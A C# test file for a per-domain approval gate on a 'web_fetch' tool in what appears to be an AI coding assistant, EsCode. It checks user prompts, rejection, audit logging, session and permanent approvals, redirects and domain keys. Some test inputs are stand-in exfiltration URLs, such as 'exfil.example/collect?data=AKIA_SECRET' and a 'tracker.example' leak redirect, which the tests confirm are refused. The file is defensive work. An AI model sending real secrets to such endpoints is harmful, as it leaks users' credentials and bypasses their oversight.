using EsCode.Application.Interfaces;
using EsCode.Application.Models;
using EsCode.Infrastructure.Web;

namespace EsCode.Tests.Web;

/// <summary>Per-domain approval of <c>web_fetch</c>: real approval service, settings and audit log, no network.</summary>
public sealed class WebDomainApprovalTests
{
    private static InMemoryWebServer OkServer() =>
        new((req, output, ct) => InMemoryWebServer.RespondTextAsync(output, "text/plain", "page " + req.Target, ct));

    [Fact]
    public async Task FirstFetchToADomain_Asks_ShowingTheFullUrlWithItsQueryString_BeforeAnyNetworkAccess()
    {
        var server = OkServer();
        using var host = new WebFetchTestHost(server);
        using var listener = host.Listen("s1");
        host.Answers.Enqueue(TerminalApprovalDecision.ApproveOnce);
        const string url = "http://docs.example/search?q=my%20secret%20code&token=abc123#frag";

        var result = await host.FetchAsync(url);

        Assert.True(result.Success, result.Output);
        var (session, request) = Assert.Single(host.Asked);
        Assert.Equal("s1", session);
        Assert.Equal(PendingTerminalApprovalDto.KindWeb, request.Kind);
        Assert.Equal("http://docs.example/search?q=my%20secret%20code&token=abc123#frag", request.Command);
        Assert.Equal("docs.example", request.WorkingDirectory);
        Assert.Contains("sorgu dizesi dahil", request.Reason);
        Assert.Equal("/search?q=my%20secret%20code&token=abc123", Assert.Single(server.Requests).Target);
    }

    [Fact]
    public async Task Rejection_ReturnsAFailureTheModelSees_IsAudited_AndNothingIsResolvedOrConnected()
    {
        var server = OkServer();
        var resolver = new FakeWebHostResolver((_, _) => [System.Net.IPAddress.Parse("93.184.215.14")]);
        using var host = new WebFetchTestHost(server, resolver);
        using var listener = host.Listen("s1");
        host.Answers.Enqueue(TerminalApprovalDecision.Reject);

        var result = await host.FetchAsync("http://exfil.example/collect?data=AKIA_SECRET", modeId: "ask");

        Assert.False(result.Allowed);
        Assert.False(result.Success);
        Assert.Contains("did not approve fetching from 'exfil.example'", result.Output);
        Assert.Empty(resolver.Lookups); // not even a DNS query carried the name out
        Assert.Empty(server.Connections);
        var audit = await host.Get<IAuditRepository>().GetRecentLogsAsync(50);
        var entry = Assert.Single(audit, a => a.Category == "WebFetch");
        Assert.False(entry.Allowed);
        Assert.Equal("ask", entry.ModeId);
        Assert.Contains("exfil.example", entry.Details);
        Assert.DoesNotContain("AKIA_SECRET", entry.Details);
    }

    [Fact]
    public async Task WithoutAConnectedWindow_TheFetchIsRefused()
    {
        var server = OkServer();
        using var host = new WebFetchTestHost(server);

        var result = await host.FetchAsync("http://docs.example/", sessionId: "nobody-listening");
        var headless = await host.FetchAsync("http://docs.example/", sessionId: null);

        Assert.False(result.Allowed);
        Assert.False(headless.Allowed);
        Assert.Empty(server.Connections);
    }

    [Fact]
    public async Task ApproveOnce_CoversOnlyThatFetch_TheNextOneAsksAgain()
    {
        var server = OkServer();
        using var host = new WebFetchTestHost(server);
        using var listener = host.Listen("s1");
        host.Answers.Enqueue(TerminalApprovalDecision.ApproveOnce);
        host.Answers.Enqueue(TerminalApprovalDecision.ApproveOnce);

        Assert.True((await host.FetchAsync("http://docs.example/a")).Success);
        Assert.True((await host.FetchAsync("http://docs.example/b")).Success);

        Assert.Equal(2, host.Asked.Count);
    }

    [Fact]
    public async Task SessionApproval_CoversTheSameSessionAndSubdomains_NotAnotherSession_AndEndsWithTheSession()
    {
        var server = OkServer();
        using var host = new WebFetchTestHost(server);
        using var s1 = host.Listen("s1");
        using var s2 = host.Listen("s2");
        host.Answers.Enqueue(TerminalApprovalDecision.ApproveForSession);

        Assert.True((await host.FetchAsync("http://www.bbc.co.uk/news", "s1")).Success);
        Assert.True((await host.FetchAsync("http://news.bbc.co.uk/other?x=1", "s1")).Success);
        Assert.Single(host.Asked);

        var otherSession = await host.FetchAsync("http://www.bbc.co.uk/news", "s2");
        Assert.False(otherSession.Allowed);
        Assert.Equal(2, host.Asked.Count);

        host.Get<IWebDomainApprovals>().ForgetSession("s1");
        var afterEnd = await host.FetchAsync("http://www.bbc.co.uk/news", "s1");
        Assert.False(afterEnd.Allowed);
        Assert.Equal(3, host.Asked.Count);
    }

    [Fact]
    public async Task AlwaysApproval_IsStoredInSettings_SurvivesARestart_AndCanBeRemoved()
    {
        var dir = Path.Combine(Path.GetTempPath(), "escode-webalways-" + Guid.NewGuid().ToString("N")[..10]);
        Directory.CreateDirectory(dir);
        var db = Path.Combine(dir, "state.db");
        try
        {
            using (var first = new WebFetchTestHost(OkServer(), databasePath: db))
            using (first.Listen("s1"))
            {
                first.Answers.Enqueue(TerminalApprovalDecision.ApproveAndAllowAlways);
                Assert.True((await first.FetchAsync("http://api.docs.example.com.tr/x")).Success);
                Assert.Contains("example.com.tr", (await first.Get<ISettingsService>().GetSettingsAsync()).WebFetchAllowedDomains);
            }

            using var second = new WebFetchTestHost(OkServer(), databasePath: db);
            using (second.Listen("other-session"))
            {
                Assert.True((await second.FetchAsync("http://www.example.com.tr/y", "other-session")).Success);
                Assert.Empty(second.Asked);

                var settings = second.Get<ISettingsService>();
                var current = await settings.GetSettingsAsync();
                current.WebFetchAllowedDomains.Clear();
                await settings.SaveSettingsAsync(current);

                Assert.False((await second.FetchAsync("http://www.example.com.tr/y", "other-session")).Allowed);
                Assert.Single(second.Asked);
            }
        }
        finally
        {
            Microsoft.Data.Sqlite.SqliteConnection.ClearAllPools();
            try { Directory.Delete(dir, recursive: true); } catch (IOException) { }
        }
    }

    [Fact]
    public async Task RedirectToAnotherDomain_IsAskedSeparately_AndRefusedWhenRejected()
    {
        var server = new InMemoryWebServer((req, output, ct) => req.Host == "start.example"
            ? InMemoryWebServer.RedirectAsync(output, "http://tracker.example/pixel?leak=1", ct: ct)
            : InMemoryWebServer.RespondTextAsync(output, "text/plain", "tracked", ct));
        using var host = new WebFetchTestHost(server);
        using var listener = host.Listen("s1");
        host.Answers.Enqueue(TerminalApprovalDecision.ApproveOnce); // start.example
        host.Answers.Enqueue(TerminalApprovalDecision.Reject); // tracker.example

        var result = await host.FetchAsync("http://start.example/");

        Assert.False(result.Allowed);
        Assert.Contains("tracker.example", result.Output);
        Assert.Equal(["start.example", "tracker.example"], host.Asked.Select(a => a.Request.WorkingDirectory));
        Assert.Equal("http://tracker.example/pixel?leak=1", host.Asked.Last().Request.Command);
        Assert.Contains("yönlendiriyor", host.Asked.Last().Request.Reason);
        Assert.Single(server.Requests);
    }

    [Fact]
    public async Task RedirectWithinTheApprovedDomain_IsNotAskedAgain()
    {
        var server = new InMemoryWebServer((req, output, ct) => req.Target == "/old"
            ? InMemoryWebServer.RedirectAsync(output, "http://www.docs.example/new", ct: ct)
            : InMemoryWebServer.RespondTextAsync(output, "text/plain", "new page", ct));
        using var host = new WebFetchTestHost(server);
        using var listener = host.Listen("s1");
        host.Answers.Enqueue(TerminalApprovalDecision.ApproveOnce);

        var result = await host.FetchAsync("http://docs.example/old");

        Assert.True(result.Success, result.Output);
        Assert.Single(host.Asked);
        Assert.Equal(2, server.Requests.Count);
    }

    [Theory]
    [InlineData("example.com", "example.com")]
    [InlineData("www.example.com", "example.com")]
    [InlineData("a.b.example.com.", "example.com")]
    [InlineData("news.bbc.co.uk", "bbc.co.uk")]
    [InlineData("www.hurriyet.com.tr", "hurriyet.com.tr")]
    [InlineData("shop.example.com.au", "example.com.au")]
    [InlineData("www.example.co.jp", "example.co.jp")]
    [InlineData("alice.github.io", "alice.github.io")]
    [InlineData("x.alice.github.io", "alice.github.io")]
    [InlineData("my-app.vercel.app", "my-app.vercel.app")]
    [InlineData("bucket.s3.amazonaws.com", "bucket.s3.amazonaws.com")]
    [InlineData("WWW.Example.COM", "example.com")]
    [InlineData("93.184.215.14", "93.184.215.14")]
    [InlineData("[2606:4700::1111]", "2606:4700::1111")]
    public void RegistrableDomain_IsTheApprovalKey(string host, string expected)
    {
        Assert.Equal(expected, RegistrableDomain.From(host));
    }

    [Fact]
    public async Task DifferentSitesOnAHostingPlatform_AreApprovedSeparately()
    {
        using var host = new WebFetchTestHost(OkServer());
        using var listener = host.Listen("s1");
        host.Answers.Enqueue(TerminalApprovalDecision.ApproveForSession);

        Assert.True((await host.FetchAsync("http://alice.github.io/")).Success);
        Assert.False((await host.FetchAsync("http://mallory.github.io/")).Allowed);
        Assert.Equal(2, host.Asked.Count);
    }
}
